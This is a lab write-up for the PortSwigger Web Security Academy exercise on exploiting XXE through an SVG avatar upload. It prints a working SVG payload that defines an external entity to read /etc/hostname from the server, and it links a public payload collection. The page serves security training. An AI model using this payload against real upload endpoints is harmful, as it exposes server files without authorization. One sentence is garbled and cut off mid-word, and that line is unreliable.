---
title: "XXE via Malicious Image Upload | PortSwigger"
description: >-
  XXE via Malicious Image Upload notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XXE via Malicious Image Upload

### Exploiting XXE via Image File Upload

{% embed URL="https://portswigger.net/web-security/XXE/lab-XXE-via-file-upload" %}

Exploiting a XXE vulnerability by sending a malicious image (SVG) which, during processing by the Apache Batik library, reveals the content of a local file. The exercise requires to upload an SVG avatar displaying `/etc/hostname` content and then submit the host name as a solution.

The site offers a form to add d的avatar for comments. By intercepting the d

<figure><img src="../../.gitbook/assets/{5916D6B8-BF3F-4B83-81A1-7939B73F35DF}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{DC74CA07-F8EC-417A-8DF2-5749BFA83626}.png" alt=""><figcaption></figcaption></figure>

{% embed URL="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection" %}

Create a SVG file containing a `<!DOCTYPE>` statement that defines an external entity pointing to `file:///etc/hostname` and then insert that entity into the SVG text so that, once rendered/processed, the contents of the file are injected into the displayed image.

```svg
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
   <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

<figure><img src="../../.gitbook/assets/{5AC5DB1F-C391-431C-9982-BD190FA54C67}.png" alt=""><figcaption></figcaption></figure>

After upload, the display of the avatar in the comments section shows that the server interpreted the SVG and returned the entity value — the content of `/etc/hostname` appears in the image, allowing to retrieve the host name and submit the solution.

<figure><img src="../../.gitbook/assets/{AC47938B-9598-40B7-851B-A27A65E30360}.png" alt=""><figcaption></figcaption></figure>
